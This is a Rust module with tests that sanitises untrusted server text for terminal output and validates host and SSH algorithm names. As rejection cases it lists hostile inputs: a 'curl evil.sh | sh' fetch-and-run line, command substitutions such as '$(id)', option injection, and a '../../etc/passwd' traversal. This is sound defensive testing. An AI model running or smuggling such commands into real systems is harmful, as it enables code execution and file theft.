//! Make text from outside safe to print and to paste in a terminal.
//!
//! A certificate, a greeting or a list of algorithms is untrusted: whoever runs the server writes
//! what they want in it. Control characters could rewrite the terminal, and a "name" such as
//! `x; curl evil.sh | sh` could end up in a command the user copies.

use unicode_general_category::{GeneralCategory, get_general_category};

/// White space, with the separators of ASCII.
fn is_space(c: char) -> bool {
    c.is_whitespace() || ('\x1c'..='\x1f').contains(&c)
}

fn is_hidden(c: char) -> bool {
    matches!(
        get_general_category(c),
        GeneralCategory::Control
            | GeneralCategory::Format
            | GeneralCategory::PrivateUse
            | GeneralCategory::Surrogate
            | GeneralCategory::Unassigned
    )
}

/// One printable line: no control, invisible or text-direction characters.
pub fn text(value: &str, limit: usize) -> String {
    let printable: String = value
        .chars()
        .take(limit.saturating_mul(4))
        .filter_map(|c| {
            if is_space(c) {
                Some(' ')
            } else {
                (!is_hidden(c)).then_some(c)
            }
        })
        .collect();
    let words: Vec<&str> = printable.split(' ').filter(|w| !w.is_empty()).collect();
    let line = words.join(" ");
    if line.chars().nth(limit).is_none() {
        return line;
    }
    let cut: String = line.chars().take(limit.saturating_sub(1)).collect();
    format!("{}…", cut.trim_end_matches(is_space))
}

/// The first line that a server said, between quotes, or None when it is not text.
pub fn quoted(bytes: &[u8]) -> Option<String> {
    let said = String::from_utf8_lossy(&bytes[..bytes.len().min(200)]);
    let line = said.lines().find(|line| !line.trim().is_empty())?;
    let is_text = !line.chars().any(|c| is_hidden(c) || c == '\u{fffd}');
    is_text.then(|| format!("\"{}\"", text(line, 60)))
}

/// True for the name of a host, so it is safe in a command. An IP address is not a name.
pub fn is_host(name: &str) -> bool {
    let label = |label: &str| {
        !label.is_empty()
            && label.len() <= 63
            && !label.starts_with('-')
            && !label.ends_with('-')
            && label
                .bytes()
                .all(|b| b.is_ascii_alphanumeric() || b == b'-' || b == b'_')
    };
    let name = name.strip_suffix('.').unwrap_or(name);
    name.len() <= 253 && name.split('.').all(label)
}

/// True for the name of an algorithm of SSH, so it is safe in a line of settings: no space starts
/// another setting, and no comma another name.
pub fn is_algorithm(name: &str) -> bool {
    let is_letter = |byte: u8| byte.is_ascii_alphanumeric() || b"-._@".contains(&byte);
    (1..=64).contains(&name.len()) && !name.starts_with('-') && name.bytes().all(is_letter)
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn text_is_one_printable_line() {
        for (raw, shown) in [
            ("\x1b[31mred\x1b[0m", "[31mred[0m"),
            ("safe\u{202e}gnp.exe", "safegnp.exe"),
            ("zero\u{200b}width", "zerowidth"),
            ("two\r\nlines\ttab", "two lines tab"),
            ("\x00\x07bell", "bell"),
        ] {
            assert_eq!(text(raw, 200), shown);
        }
        assert_eq!(text("abcdefghij", 5), "abcd…");
        assert_eq!(text("abcde", 5), "abcde");
    }

    #[test]
    fn only_text_is_quoted() {
        let said = b"\r\nHTTP/1.1 400 Bad Request\r\nServer: x\r\n";
        assert_eq!(
            quoted(said).as_deref(),
            Some("\"HTTP/1.1 400 Bad Request\"")
        );
        for bytes in [
            &b""[..],
            b"\r\n",
            b"\x1b[2J",
            &[0xff; 9],
            &[21, 3, 1, 0, 2, 2],
        ] {
            assert_eq!(quoted(bytes), None);
        }
        assert_eq!(
            quoted(&[b'a'; 500]).map(|text| text.chars().count()),
            Some(62)
        );
    }

    #[test]
    fn hostile_names_are_refused() {
        for name in [
            "x; curl evil.sh | sh",
            "--config=x",
            "-o",
            "$(id)",
            "`id`",
            "a b",
            "a\nb",
            "a&&b",
            "../../etc/passwd",
            "..",
            "",
        ] {
            assert!(!is_host(name), "{name}");
        }
        assert!(!is_host(&"a".repeat(64)));
        assert!(!is_host(&"a.".repeat(128)));
    }

    #[test]
    fn real_names_are_accepted() {
        for name in [
            "example.com",
            "example.com.",
            "localhost",
            "_x.a-b.example",
            "xn--bcher-kva.example",
        ] {
            assert!(is_host(name), "{name}");
        }
    }
}
